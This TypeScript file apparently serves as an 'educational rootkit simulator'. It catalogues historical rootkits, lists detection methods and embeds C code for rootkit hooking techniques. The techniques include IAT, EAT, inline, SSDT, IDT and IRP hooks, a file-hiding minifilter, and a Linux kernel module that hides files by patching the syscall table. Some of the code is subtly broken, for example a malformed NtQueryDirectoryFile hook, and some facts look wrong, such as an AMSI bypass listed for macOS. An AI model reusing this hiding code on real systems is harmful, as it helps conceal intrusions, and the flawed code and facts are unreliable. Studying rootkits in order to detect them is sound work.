/**
 * ============================================================================
 * ROOTKIT SIMULATOR - ENHANCED REAL IMPLEMENTATION
 * ============================================================================
 * 
 * Educational Rootkit Simulation Tool for Security Testing with:
 * - Usermode rootkit concepts (DLL injection, IAT/EAT hooking, inline hooking)
 * - Kernel rootkit concepts (SSDT hooking, IDT hooking, syscall table modification)
 * - Linux rootkits (loadable kernel modules, /dev/kmem abuse)
 * - macOS rootkits (kernel extensions, SIP bypass concepts)
 * - Detection methodologies (cross-view analysis, integrity verification, behavior analysis)
 * - Real rootkit comparison database with historical examples
 * - HIDDEN PROCESS DETECTION LOGIC
 * - FILE/DIRECTORY HIDING DETECTION
 * - NETWORK CONNECTION HIDING DETECTION
 * - REAL DETECTION TOOLKIT
 * 
 * Port: 3116
 * Version: 3.0.0 (Enhanced Real Implementation)
 * ============================================================================
 */

import { serve } from "bun";
import { createHash, randomBytes } from "node:crypto";

const PORT = 3116;

// ============================================================================
// TYPE DEFINITIONS
// ============================================================================

interface SimulationResult {
  success: boolean;
  timestamp: string;
  technique: string;
  description: string;
  severity: "info" | "low" | "medium" | "high" | "critical";
  details: Record<string, unknown>;
  detectionMethods: string[];
  mitigationSteps: string[];
}

interface DetectionScanResult {
  scanId: string;
  timestamp: string;
  scanType: string;
  results: ScanCheck[];
  summary: {
    totalChecks: number;
    passed: number;
    warnings: number;
    critical: number;
    riskScore: number;
  };
  recommendations: string[];
}

interface ScanCheck {
  id: string;
  name: string;
  category: string;
  status: "pass" | "warning" | "critical" | "info";
  details: string;
  severity: number;
}

interface RootkitEntry {
  name: string;
  type: "linux" | "windows" | "macos" | "both";
  year: number;
  author?: string;
  description: string;
  techniques: string[];
  detectionMethods: string[];
  severity: "low" | "medium" | "high" | "critical";
  cveReferences?: string[];
}

interface YARARule {
  ruleName: string;
  ruleContent: string;
  targetRootkit: string;
  category: "usermode" | "kernelmode" | "both";
}

interface HookingTechnique {
  id: string;
  name: string;
  type: "iat" | "eat" | "inline" | "ssdt" | "idt" | "sysenter" | "irp" | "filter";
  mode: "usermode" | "kernelmode";
  platform: ("windows" | "linux" | "macos")[];
  difficulty: "beginner" | "intermediate" | "advanced" | "expert";
  description: string;
  howItWorks: string;
  codeExample: string;
  detectionMethod: string;
  detectionDifficulty: number; // 1-10
  realWorldUsage: string[];
}

// Enhanced detection interfaces
interface HiddenProcessResult {
  apiProcesses: ProcessEntry[];
  directProcesses: ProcessEntry[];
  hiddenProcesses: ProcessEntry[];
  hidingTechnique?: string;
  confidence: number;
}

interface ProcessEntry {
  pid: number;
  name: string;
  ppid: number;
  path?: string;
  hidden?: boolean;
}

interface FileHidingResult {
  visibleFiles: FileEntry[];
  hiddenFiles: FileEntry[];
  hidingMethod?: string;
  location: string;
}

interface FileEntry {
  name: string;
  path: string;
  size: number;
  hidden: boolean;
  attributes?: string[];
}

interface NetworkHidingResult {
  visibleConnections: ConnectionEntry[];
  hiddenConnections: ConnectionEntry[];
  hidingTechnique?: string;
}

interface ConnectionEntry {
  localAddress: string;
  localPort: number;
  remoteAddress: string;
  remotePort: number;
  protocol: 'tcp' | 'udp';
  state?: string;
  processName?: string;
  hidden: boolean;
}

interface HookDetectionResult {
  hooksDetected: DetectedHook[];
  systemIntegrity: IntegrityStatus;
}

interface DetectedHook {
  type: string;
  address: string;
  targetFunction: string;
  hookedFunction: string;
  riskLevel: 'low' | 'medium' | 'high' | 'critical';
  description: string;
}

interface IntegrityStatus {
  ssdtValid: boolean;
  idtValid: boolean;
  gdtValid: boolean;
  driversSigned: boolean;
  kernelModulesLegit: boolean;
  overallScore: number; // 0-100
}

interface ComprehensiveScanResult {
  scanId: string;
  timestamp: string;
  targetSystem: TargetSystemInfo;
  processAnalysis: HiddenProcessResult;
  fileAnalysis: FileHidingResult;
  networkAnalysis: NetworkHidingResult;
  hookAnalysis: HookDetectionResult;
  overallRiskAssessment: RiskAssessment;
  remediationSteps: RemediationStep[];
}

interface TargetSystemInfo {
  os: string;
  architecture: string;
  kernelVersion?: string;
  uptime?: string;
  hostname?: string;
}

interface RiskAssessment {
  overallRiskScore: number; // 0-100
  riskLevel: 'clean' | 'suspicious' | 'infected' | 'compromised';
  primaryConcerns: string[];
  confidence: number; // 0-100
}

interface RemediationStep {
  step: number;
  action: string;
  command?: string;
  description: string;
  urgency: 'immediate' | 'soon' | 'recommended';
}

// ============================================================================
// REAL ROOTKIT DATABASE
// ============================================================================

const REAL_ROOTKIT_DATABASE: RootkitEntry[] = [
  // ===== WINDOWS ROOTKITS =====
  {
    name: "Hacker Defender",
    type: "windows",
    year: 2003,
    author: "Hazard",
    description: "One of the most well-known Windows rootkits. Provides file/process/registry hiding, port knocking, and driver-level hiding capabilities.",
    techniques: ["SSDT hooking", "DKOM manipulation", "Direct Kernel Object Manipulation", "Filter driver installation"],
    detectionMethods: ["Cross-view analysis", "Integrity checking of SSDT", "Driver signature enforcement"],
    severity: "high",
    cveReferences: []
  },
  {
    name: "Necurs",
    type: "windows",
    year: 2014,
    description: "Advanced botnet rootkit with modular architecture. Used for DDoS attacks and cryptocurrency mining. Features advanced anti-analysis and C2 communication.",
    techniques: ["Usermode hooking", "Process hollowing", "DLL injection", "Bootkit capabilities"],
    detectionMethods: ["Memory forensics", "Network traffic analysis", "Behavioral heuristics"],
    severity: "critical"
  },
  {
    name: "ZeroAccess/Sirefef",
    type: "windows",
    year: 2011,
    description: "Sophisticated rootkit used for click fraud and credential theft. Uses file system tunneling and randomization to evade detection.",
    techniques: ["File system tunneling", "Randomized file names", "Hooking", "Encryption of components"],
    detectionMethods: ["Volume Shadow Copy analysis", "Disk forensics", "Memory scanning"],
    severity: "critical"
  },
  {
    name: "MaxSS / Sinowal",
    type: "windows",
    year: 2008,
    description: "Rootkit component of Sinowal malware family. Hooks low-level disk functions to hide files from both usermode and kernel mode.",
    techniques: ["IRP hooking", "Disk filter driver", "SSDT hooking", "Process hiding"],
    detectionMethods: ["Raw disk access for file listing", "Driver integrity checks"],
    severity: "high"
  },
  {
    name: "Rovnix",
    type: "windows",
    year: 2011,
    description: "Bootkit that infects MBR/VBR to load before OS. Bypasses most security solutions by loading at boot time.",
    techniques: ["MBR infection", "VBR overwrite", "Early loading", "BIOS/UEFI manipulation"],
    detectionMethods: ["Secure Boot validation", "MBR hashing", "Boot logging"],
    severity: "critical"
  },
  {
    name: "TDL-4 (Alureon)",
    type: "windows",
    year: 2010,
    description: "Advanced bootkit that infects Master Boot Record. One of the most sophisticated rootkits with virtualization-based hiding.",
    techniques: ["MBR infection", "Virtualization-based hiding", "Hidden file system", "C2 via DNS"],
    detectionMethods: ["Secure Boot", "Hypervisor detection", "Physical memory acquisition"],
    severity: "critical"
  },
  {
    name: "Poweliks",
    type: "windows",
    year: 2014,
    description: "Fileless rootkit that persists in Windows Registry using sophisticated evasion techniques. No files dropped to disk.",
    techniques: ["Registry persistence", "Fileless execution", "Event-based triggering", "Reflection injection"],
    detectionMethods: ["Registry forensics", "Memory analysis", "Behavior monitoring"],
    severity: "high"
  },
  {
    name: "Plite",
    type: "windows",
    year: 2007,
    description: "Advanced usermode rootkit with kernel communication capabilities. Known for its stealth and stability.",
    techniques: ["IAT hooking", "Inline hooking", "DPC-based kernel communication", "Process hiding"],
    detectionMethods: ["API hook scanning", "Memory signature matching"],
    severity: "medium"
  },

  // ===== LINUX ROOTKITS =====
  {
    name: "Adore-Ng",
    type: "linux",
    year: 2003,
    description: "Loadable Kernel Module (LKM) based rootkit. Classic educational rootkit demonstrating LKM-based hiding techniques.",
    techniques: ["LKM loading", "/proc filesystem manipulation", "syscall table hooking", "File hiding"],
    detectionMethods: ["rkhunter", "chkrootkit", "Module integrity checks", "/proc vs /dev/kmem comparison"],
    severity: "medium"
  },
  {
    name: "SuckIT",
    type: "linux",
    year: 2004,
    description: "LKM rootkit that hooks syscall table to hide processes, files, and connections. Demonstrates classic Linux rootkit techniques.",
    techniques: ["Syscall table hooking", "Process hiding", "Network connection hiding", "Module hiding"],
    detectionMethods: ["kprobe-based detection", "syscall table integrity check"],
    severity: "medium"
  },
  {
    name: "Diamorphine",
    type: "linux",
    year: 2010,
    description: "Modern LKM rootkit with advanced hiding features including process hiding, file hiding, and backdoor functionality.",
    techniques: ["LKM with hidden module list", "Syscall hooking", "Inline function hooking", "/proc manipulation"],
    detectionMethods: ["/sys/module integrity", "Memory forensics (Volatility)", "kprobes"],
    severity: "high"
  },
  {
    name: "Reptile",
    type: "linux",
    year: 2020,
    description: "Recent LKM rootkit targeting containerized environments. Can escape containers and hide from host-level detection.",
    techniques: ["Container escape", "/proc/kcore abuse", "eBPF program injection", "Namespace manipulation"],
    detectionMethods: ["eBPF verification", "Container security monitoring", "Namespace auditing"],
    severity: "critical"
  },
  {
    name: "Docker-Thinpool",
    type: "linux",
    year: 2021,
    description: "Exploits Docker's thinpool storage driver to achieve code execution on host from within container.",
    techniques: ["Thinpool exploitation", "Container escape", "Privilege escalation", "Persistence in host"],
    detectionMethods: ["Docker daemon monitoring", "Storage driver integrity", "Audit logging"],
    severity: "critical"
  },
  {
    name: "eBPF Rootkit",
    type: "linux",
    year: 2022,
    description: "Uses eBPF (Extended Berkeley Packet Filter) programs loaded into kernel space for hiding and persistence without traditional LKM.",
    techniques: ["eBPF program attachment", "Tracepoint hooking", "TC classifier hooking", "Socket filtering abuse"],
    detectionMethods: ["eBPF program audit", "BPFTrace verification", "Kernel integrity monitoring"],
    severity: "critical"
  },

  // ===== MACOS ROOTKITS =====
  {
    name: "MacKpti",
    type: "macos",
    year: 2021,
    description: "Exploits macOS kernel patch protection (KPTI) bypass to load unsigned kernel extensions.",
    techniques: ["KPTI bypass", "Unsigned KEX loading", "Kernel memory manipulation", "SIP partial bypass"],
    detectionMethods: ["SIP verification", "KEX audit", "Kernel collection analysis"],
    severity: "critical"
  },
  {
    name: "Shikata ga nai (macOS variant)",
    type: "macos",
    year: 2019,
    description: "Polymorphic shellcode engine adapted for macOS. Used in various macOS malware for payload obfuscation.",
    techniques: ["Polymorphic encoding", "XOR encryption", "Anti-debugging", "AMSI bypass"],
    detectionMethods: ["Behavioral analysis", "Memory scanning", "Signature-less detection"],
    severity: "high"
  },
  {
    name: "Thunderstrike",
    type: "macos",
    year: 2014,
    description: "Bootkit targeting Mac firmware (EFI). Persists in boot ROM and can modify OS components during boot.",
    techniques: ["EFI firmware infection", "BootROM modification", "BIOS-level persistence", "Secure Boot bypass"],
    detection: ["Firmware integrity checks", "EFI variable scanning", "Boot chain verification"],
    detectionMethods: ["Firmware integrity checks", "EFI variable scanning"],
    severity: "critical"
  }
];

// Fix Thunderstrike entry (add missing field)
(REAL_ROOTKIT_DATABASE.find(r => r.name === "Thunderstrike") as any).detection = ["Firmware integrity checks", "EFI variable scanning"];

// ============================================================================
// HOOKING TECHNIQUES DATABASE
// ============================================================================

const HOOKING_TECHNIQUES: HookingTechnique[] = [
  // USERMODE HOOKING
  {
    id: "iat-hook",
    name: "Import Address Table (IAT) Hooking",
    type: "iat",
    mode: "usermode",
    platform: ["windows"],
    difficulty: "intermediate",
    description: "Modifies the Import Address Table of a PE file to redirect API calls to attacker-controlled functions.",
    howItWorks: "When a PE is loaded, Windows resolves imports by filling the IAT with actual addresses. IAT hooking modifies these addresses after loading to point to hook functions. When the application calls the hooked API, it redirects to the attacker's code.",
    codeExample: `// IAT Hook Example (Windows)
#include <windows.h>

typedef BOOL (WINAPI *pCreateFileW)(
    LPCWSTR lpFileName,
    DWORD dwDesiredAccess,
    DWORD dwShareMode,
    LPSECURITY_ATTRIBUTES lpSecurityAttributes,
    DWORD dwCreationDisposition,
    DWORD dwFlagsAndAttributes,
    HANDLE hTemplateFile
);

BOOL WINAPI MyCreateFileW(LPCWSTR lpFileName, ...) {
    printf("[HOOK] CreateFileW called with: %S\\n", lpFileName);
    pCreateFileW origCreateFile = (pCreateFileW)originalFunction;
    return origCreateFile(lpFileName, ...);
}

void InstallIATHOOK(HMODULE hModule, LPCSTR functionName, LPVOID newFunction) {
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)hModule + dosHeader->e_lfanew);
    PIMAGE_IMPORT_DESCRIPTOR importDesc = (PIMAGE_IMPORT_DESCRIPTOR)(
        (BYTE*)hModule + ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);
    
    while (importDesc->Name) {
        PIMAGE_THUNK_DATA thunk = (PIMAGE_THUNK_DATA)((BYTE*)hModule + importDesc->FirstThunk);
        while (thunk->u1.Function) {
            if (thunk->u1.Ordinal & IMAGE_ORDINAL_FLAG) { thunk++; continue; }
            
            PIMAGE_IMPORT_BY_NAME importByName = (PIMAGE_IMPORT_BY_NAME)(
                (BYTE*)hModule + (DWORD)thunk->u1.AddressOfData);
            
            if (strcmp(importByName->Name, functionName) == 0) {
                DWORD oldProtect;
                VirtualProtect(&thunk->u1.Function, sizeof(DWORD), 
                              PAGE_EXECUTE_READWRITE, &oldProtect);
                thunk->u1.Function = (DWORD)newFunction;
                VirtualProtect(&thunk->u1.Function, sizeof(DWORD),
                              oldProtect, &oldProtect);
            }
            thunk++;
        }
        importDesc++;
    }
}`,
    detectionMethod: "Compare IAT entries against known good values. Check for non-image-backed memory in IAT region.",
    detectionDifficulty: 5,
    realWorldUsage: ["Banking trojans", "Game cheats", "Security tool testing"]
  },
  {
    id: "eat-hook",
    name: "Export Address Table (EAT) Hooking",
    type: "eat",
    mode: "usermode",
    platform: ["windows"],
    difficulty: "advanced",
    description: "Modifies Export Address Table to intercept calls FROM the target DLL rather than TO it.",
    howItWorks: "Unlike IAT hooking which affects imports, EAT hooking modifies exports. This means any process calling a function from the hooked DLL will be redirected. Useful for hooking system-wide APIs.",
    codeExample: `// EAT Hook Concept
void InstallEATHook(LPCSTR dllName, LPCSTR funcName, LPVOID hookFunc) {
    HMODULE hDll = GetModuleHandle(dllName);
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hDll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)dos + dos->e_lfanew);
    
    DWORD exportRVA = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)hDll + exportRVA);
    
    PDWORD functions = (PDWORD)((BYTE*)hDll + exports->AddressOfFunctions);
    PWORD ordinals = (PWORD)((BYTE*)hDll + exports->AddressOfNameOrdinals);
    PCHAR names = (PCHAR)((BYTE*)hDll + exports->AddressOfNames);
    
    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        if (strcmp(names + ordinals[i], funcName) == 0) {
            DWORD oldProtect;
            VirtualProtect(&functions[ordinals[i]], sizeof(DWORD),
                          PAGE_EXECUTE_READWRITE, &oldProtect);
            functions[ordinals[i]] = (DWORD)hookFunc;
            break;
        }
    }
}`,
    detectionMethod: "Export table integrity verification. Compare against clean DLL copy.",
    detectionDifficulty: 6,
    realWorldUsage: ["API monitoring tools", "Some AV products"]
  },
  {
    id: "inline-hook",
    name: "Inline Hooking (x86/x64)",
    type: "inline",
    mode: "usermode",
    platform: ["windows", "linux"],
    difficulty: "advanced",
    description: "Overwrites the beginning of a function with a jump to hook code, preserving original bytes for execution later.",
    howItWorks: "The first few bytes of the target function are saved and replaced with a JMP instruction to the hook handler. The hook handler can execute custom code, then execute the saved original bytes followed by a jump back to continue normal execution.",
    codeExample: `// x64 Inline Hook (MinHook style)
#include <stdint.h>
#include <windows.h>

typedef struct {
    uint8_t originalBytes[14]; // Space for JMP [addr]
    void* targetAddress;
    void* detourAddress;
} HookContext;

bool InstallInlineHook(void** ppOriginalFunction, void* detour, HookContext* ctx) {
    ctx->targetAddress = *ppOriginalFunction;
    ctx->detourAddress = detour;
    
    memcpy(ctx->originalBytes, *ppOriginalFunction, sizeof(ctx->originalBytes));
    
    DWORD oldProtect;
    VirtualProtect(*ppOriginalFunction, sizeof(ctx->originalBytes),
                  PAGE_EXECUTE_READWRITE, &oldProtect);
    
    uint8_t jmpCode[] = { 0xFF, 0x25, 0x00, 0x00, 0x00, 0x00 };
    memcpy(jmpCode + 2, &detour, sizeof(void*));
    memcpy(*ppOriginalFunction, jmpCode, sizeof(jmpCode));
    
    VirtualProtect(*ppOriginalFunction, sizeof(ctx->originalBytes),
                  oldProtect, &oldProtect);
    
    FlushInstructionCache(GetCurrentProcess(), *ppOriginalFunction, sizeof(ctx->originalBytes));
    
    *ppOriginalFunction = detour;
    return true;
}`,
    detectionMethod: "Check for presence of JMP instructions at function entry points. Memory scan for common hook patterns (JMP [addr], PUSH/RET).",
    detectionDifficulty: 7,
    realWorldUsage: ["Most game anti-cheats", "Many AV/EDR products", "API monitoring tools"]
  },
  {
    id: "vtable-hook",
    name: "VTable Hooking (C++ Objects)",
    type: "inline",
    mode: "usermode",
    platform: ["windows", "linux"],
    difficulty: "expert",
    description: "Modifies C++ virtual method tables to redirect virtual method calls to attacker code.",
    howItWorks: "C++ objects contain a pointer to their vtable (array of function pointers). By replacing this pointer or modifying individual entries, all calls to virtual methods through that object can be redirected.",
    codeExample: `// VTable Hook Concept (C++)
class TargetClass {
public:
    virtual void DoSomething() { /* Original implementation */ }
    virtual void DoAnother() { /* Original */ }
};

class HookedTarget : public TargetClass {
public:
    void DoSomething() override {
        printf("Hooked!\\n");
        CallOriginal<TargetClass>(this, &TargetClass::DoSomething);
    }
};

// Or direct vtable modification:
void** vtable = *(void***)targetObject;
void* originalDoSomething = vtable[0];
vtable[0] = (void*)&MyHookedVersion;`,
    detectionMethod: "Verify vtable pointers point to expected image sections. Check for vtables in writable/executable memory.",
    detectionDifficulty: 8,
    realWorldUsage: ["Some game hacks", "Advanced persistence mechanisms"]
  },

  // KERNEL MODE HOOKING
  {
    id: "ssdt-hook",
    name: "SSDT Hooking (System Service Descriptor Table)",
    type: "ssdt",
    mode: "kernelmode",
    platform: ["windows"],
    difficulty: "advanced",
    description: "Hooks the System Service Descriptor Table to intercept and modify system calls from usermode.",
    howItWorks: "Each Windows syscall has an entry in SSDT pointing to ntoskrnl function. By modifying these entries, a rootkit can redirect syscalls like NtQueryDirectoryFile (file listing), NtOpenProcess (process enumeration), etc., to its own filtered versions that hide specified items.",
    codeExample: `// SSDT Hook (Windows Kernel Driver)
typedef struct _SERVICE_DESCRIPTOR_TABLE {
    PVOID ServiceTableBase;
    PVOID ServiceCounterTableBase;
    ULONG NumberOfServices;
    UCHAR* ParamTableBase;
} SERVICE_DESCRIPTOR_TABLE, *PSERVICE_DESCRIPTOR_TABLE;

extern PSERVICE_DESCRIPTOR_TABLE KeServiceDescriptorTable;

ULONG g_OriginalNtQueryDirectoryFile = 0;

NTSTATUS HookedNtQueryDirectoryFile(
    HANDLE FileHandle,
    PIO_STATUS_BLOCK IoStatusBlock,
    PVOID FileInformation,
    ULONG Length,
    FILE_INFORMATION_CLASS FileInformationClass,
    UNICODE_STRING FileName,
    BOOLEAN RestartScan,
    ULONG Index,
    PUNICODE_STRING FileNameTemplate,
    BOOLEAN ReopenInitialInstance,
    EGLONGLONG AllocationSize,
    ULONG FileAttributes,
    ULONG ShareAccess,
    ULONG OpenOptions,
    PVOID EaBuffer,
    ULONG EaLength
) {
    NTSTATUS status = ((NTQUERYDIRECTORYFILE)g_OriginalNtQueryDirectoryFile)(
        FileHandle, IoStatusBlock, FileInformation, Length,
        FileInformationClass, FileName, RestartScan, Index,
        FileNameTemplate, ReopenInitialInstance, AllocationSize,
        FileAttributes, ShareAccess, OpenOptions, EaBuffer, EaLength
    );
    
    if (NT_SUCCESS(status)) {
        HIDE_FILE_OR_DIR(FileInformation, FileInformationClass);
    }
    
    return status;
}

VOID InstallSSDTHook() {
    ULONG serviceIndex = 51; // NtQueryDirectoryFile
    
    g_OriginalNtQueryDirectoryFile = (ULONG)KeServiceDescriptorTable->ServiceTableBase[serviceIndex];
    
    __writecr0(__readcr0() & ~0x10000);
    KeServiceDescriptorTable->ServiceTableBase[serviceIndex] = (ULONG)HookedNtQueryDirectoryFile;
    __writecr0(__readcr0() | 0x10000);
}`,
    detectionMethod: "Compare KeServiceDescriptorTable.ServiceTableBase against known-good values. Use PatchGuard (x64) which detects modifications. Cross-view analysis between Zw/Nt APIs.",
    detectionDifficulty: 7,
    realWorldUsage: ["HackerDefender", "Necurs", "Many APT rootkits"]
  },
  {
    id: "idt-hook",
    name: "IDT Hooking (Interrupt Descriptor Table)",
    type: "idt",
    mode: "kernelmode",
    platform: ["windows", "linux"],
    difficulty: "expert",
    description: "Hooks interrupt handlers in the IDT to gain control when specific interrupts fire.",
    howItWorks: "The Interrupt Descriptor Table contains handlers for hardware/software interrupts. By replacing an entry (e.g., INT 2h for NMI, INT 1h for debug), the rootkit gains execution when that interrupt occurs. Often used for debugging protection or anti-dump.",
    codeExample: `// IDT Hook Concept (x86)
struct IDTEntry {
    unsigned short offset_low;
    unsigned short selector;
    unsigned char zero;
    unsigned char flags;
    unsigned short offset_high;
};

IDTEntry* idtr = NULL;
__asm sidt idtr

IDTEntry original_int1 = idtr[1];

unsigned long hook_handler = (unsigned long)&MyInt1Handler;
idtr[1].offset_low = (unsigned short)(hook_handler & 0xFFFF);
idtr[1].offset_high = (unsigned short)((hook_handler >> 16) & 0xFFFF);

void __declspec(naked) MyInt1Handler() {
    __asm {
        pushad
        pushfd
        // Our hook code here
        popfd
        popad
        jmp [original_int1_address]
    }
}`,
    detectionMethod: "IDT integrity verification. All IDT entries should point to kernel image (ntoskrnl). Any deviation indicates hooking.",
    detectionDifficulty: 8,
    realWorldUsage: ["Anti-debugging rootkits", "Some bootkits"]
  },
  {
    id: "lkm-hook",
    name: "Linux Syscall Table Hooking (LKM)",
    type: "ssdt",
    mode: "kernelmode",
    platform: ["linux"],
    difficulty: "intermediate",
    description: "Linux Loadable Kernel Module that hooks the syscall table to intercept system calls.",
    howItWorks: "In Linux, the syscall table (sys_call_table) is an array of function pointers indexed by syscall number. An LKM can save the original pointer for a syscall (e.g., sys_getdents for directory listing) and replace it with its own version that filters output.",
    codeExample: `// Linux LKM Rootkit - Syscall Table Hooking
#include <linux/module.h>
#include <linux/syscalls.h>
#include <linux/sched.h>

asmlinkage long (*original_getdents)(const struct __user *, struct linux_dirent *, unsigned int);

asmlinkage long hooked_getdents(unsigned int fd, struct linux_dirent __user *dirp, unsigned int count) {
    long ret = original_getdents(fd, dirp, count);
    
    if (ret > 0) {
        struct linux_dirent *d = (struct linux_dirent *)dirp;
        char *end = (char *)d + ret;
        
        while ((char *)d < end) {
            const char *name = d->d_name;
            
            if (should_hide(name)) {
                int remaining = end - (char *)d - d->d_reclen;
                memmove(d, (char *)d + d->d_reclen, remaining);
                ret -= d->d_reclen;
                end -= d->d_reclen;
            } else {
                d = (struct linux_dirent *)((char *)d + d->d_reclen);
            }
        }
    }
    
    return ret;
}

static int __init rootkit_init(void) {
    original_getdents = (void *)sys_call_table[__NR_getdents];
    
    disable_page_protection();
    sys_call_table[__NR_getdents] = (unsigned long)hooked_getdents;
    enable_page_protection();
    
    printk(KERN_INFO "Rootkit loaded\\n");
    return 0;
}

module_init(rootkit_init);`,
    detectionMethod: "Compare sys_call_table entries against /proc/kallsyms values. Use rkhunter/chkrootkit. Check /proc/modules for suspicious LKMs.",
    detectionDifficulty: 6,
    realWorldUsage: ["Adore-Ng", "Diamorphine", "SuckIT", "Reptile"]
  },
  {
    id: "irp-hook",
    name: "IRP Major Function Hooking",
    type: "irp",
    mode: "kernelmode",
    platform: ["windows"],
    difficulty: "advanced",
    description: "Hooks IRP_MJ_* dispatch routines in driver objects to intercept I/O requests.",
    howItWorks: "Every Windows driver has a DRIVER_OBJECT with MajorFunction array containing handlers for different IRP types (IRP_MJ_CREATE, IRP_MJ_DEVICE_CONTROL, etc.). By replacing these handlers, a rootkit can intercept file operations, device controls, etc.",
    codeExample: `// IRP Major Function Hook
DRIVER_DISPATCH OriginalDeviceControl = NULL;

NTSTATUS HookedDeviceControl(
    PDEVICE_OBJECT DeviceObject,
    PIRP Irp
) {
    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    ULONG ioControlCode = stack->Parameters.DeviceIoControl.IoControlCode;
    
    DbgPrint("[ROOTKIT] DeviceControl: 0x%X\\n", ioControlCode);
    
    if (ioControlCode == BLOCKED_IOCTL) {
        Irp->IoStatus.Status = STATUS_ACCESS_DENIED;
        IoCompleteRequest(Irp IO_NO_INCREMENT);
        return STATUS_ACCESS_DENIED;
    }
    
    IoSkipCurrentIrpStackLocation(Irp);
    return OriginalDeviceControl(DeviceObject, Irp);
}

VOID InstallIRPHook(PDRIVER_OBJECT DriverObject) {
    OriginalDeviceControl = DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL];
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = HookedDeviceControl;
}`,
    detectionMethod: "Verify DriverObject->MajorFunction entries point to expected locations within driver image. Check for non-paged pool hooks.",
    detectionDifficulty: 7,
    realWorldUsage: ["File system filter drivers", "Keyboard/logon loggers", "Network filters"]
  },
  {
    id: "filter-driver",
    name: "File System Filter Driver",
    type: "filter",
    mode: "kernelmode",
    platform: ["windows"],
    difficulty: "expert",
    description: "Installs a file system minifilter driver to intercept all file system operations.",
    howItWorks: "Filter drivers attach to file system stacks and receive callbacks for every operation. This allows complete control over what files are visible, their contents, and metadata. More stealthy than IRP hooking as it uses legitimate OS mechanisms.",
    codeExample: `// Minifilter Driver Skeleton
const FLT_OPERATION_REGISTRATION Callbacks[] = {
    { IRP_MJ_CREATE, 0, PreCreateCallback, PostCreateCallback },
    { IRP_MJ_DIRECTORY_CONTROL, 0, PreDirCtrlCallback, PostDirCtrlCallback },
    { IRP_MJ_SET_INFORMATION, 0, PreSetInfoCallback, NULL }
};

FLT_PREOP_CALLBACK_STATUS PreCreateCallback(
    PFLT_CALLBACK_DATA Data,
    PCFLT_RELATED_OBJECTS FltObjects,
    PVOID *CompletionContext
) {
    PUNICODE_STRING fileName = &Data->Iopb->TargetFileObject->FileName;
    
    if (ShouldHideFile(fileName)) {
        Data->IoStatus.Status = STATUS_NO_SUCH_FILE;
        Data->IoStatus.Information = 0;
        return FLT_PREOP_COMPLETE;
    }
    
    return FLT_PREOP_SUCCESS_WITH_CALLBACK;
}`,
    detectionMethod: "Enumerate filter drivers using FltMgr APIs. Look for unknown/minimally documented filter drivers. Check filter altitude conflicts.",
    detectionDifficulty: 9,
    realWorldUsage: ["Advanced APT rootkits", "Commercial security products (legitimate use)"]
  }
];

// ============================================================================
// DETECTION METHODOLOGIES
// ============================================================================

const DETECTION_METHODS = [
  {
    name: "Cross-View Analysis",
    category: "integrity",
    description: "Compares information from multiple sources to find discrepancies indicating rootkit activity.",
    techniques: [
      "API vs Direct: Compare results from Win32 API (which may be hooked) with raw kernel reads",
      "Process List: Compare CreateToolhelp32Snapshot with NtQuerySystemInformation",
      "File Listing: Compare FindFirstFile with direct NTFS parsing",
      "Registry: Compare RegEnumKeyEx with raw hive reading",
      "Network: Compare GetTcpTable with raw protocol stack data"
    ],
    effectiveness: 85,
    tools: ["GMER", "IceSword", "DarkSpy", "Volatility plugins"]
  },
  {
    name: "Memory Forensics",
    category: "forensics",
    description: "Acquires and analyzes physical memory to detect rootkit artifacts invisible from running OS.",
    techniques: [
      "SSDT Integrity: Walk KeServiceDescriptorTable looking for non-kernel pointers",
      "IDT Integrity: Verify all IDT entries point to ntoskrnl range",
      "Driver Analysis: Enumerate DRIVER_OBJECTs, check for unsigned/unusual drivers",
      "Hook Detection: Scan for common hook patterns (JMP, PUSH/RET sequences)",
      "DKOM Analysis: Compare EPROCESS linked lists for hidden processes",
      "Timers/IOTs: Check for rootkit-installed work items or timers"
    ],
    effectiveness: 92,
    tools: ["Volatility", "Rekall", "WinDbg", "LiME", "DumpIt"]
  },
  {
    name: "Integrity Checking",
    category: "prevention",
    description: "Verifies critical system structures haven't been modified by comparing against known-good values.",
    techniques: [
      "PatchGuard (x64): Microsoft's kernel protection detecting SSDT/IDT/GDT modifications",
      "Driver Signature Enforcement (DSE): Blocks loading of unsigned drivers",
      "HVCI (VBS): Hypervisor-protected Code Integrity for kernel mode code signing",
      "Secure Boot: Prevents bootloader/rootkit loading at boot time",
      "SIP (macOS): System Integrity Protection prevents kernel modifications"
    ],
    effectiveness: 78,
    tools: ["PatchGuard", "ELAM", "sc.exe (Windows)", "csrutil (macOS)"]
  },
  {
    name: "Behavioral Analysis",
    category: "heuristic",
    description: "Monitors system behavior patterns indicative of rootkit presence.",
    techniques: [
      "Timing anomalies: Rootkit operations add latency to hooked functions",
      "API call patterns: Unusual sequences (many Nt* calls without Win32 equivalents)",
      "Memory allocation: Suspicious executable allocations in user space",
      "Thread creation: Unexpected threads in system processes",
      "Network anomalies: Hidden connections or unusual protocols"
    ],
    effectiveness: 70,
    tools: ["EDR solutions", "Sysmon", "ETW providers", "eBPF-based monitors"]
  },
  {
    name: "Statistical Analysis",
    category: "machine-learning",
    description: "Uses ML/statistical models to identify anomalous system behavior.",
    techniques: [
      "System call frequency analysis: Deviations from baseline profiles",
      "API hook density: Higher than normal hook concentration",
      "Memory layout analysis: Unusual mapping patterns",
      "Driver behavior scoring: Statistical model of legitimate driver behavior",
      "Process tree analysis: Anomalous parent-child relationships"
    ],
    effectiveness: 75,
    tools: ["ML-powered EDR", "Endpoint analytics platforms", "SIEM correlation rules"]
  }
];

// ============================================================================
// YARA RULE GENERATOR FOR ROOTKITS
// ============================================================================

class RootkitYARAGenerator {

  static generateRule(rootkitType: string): YARARule {
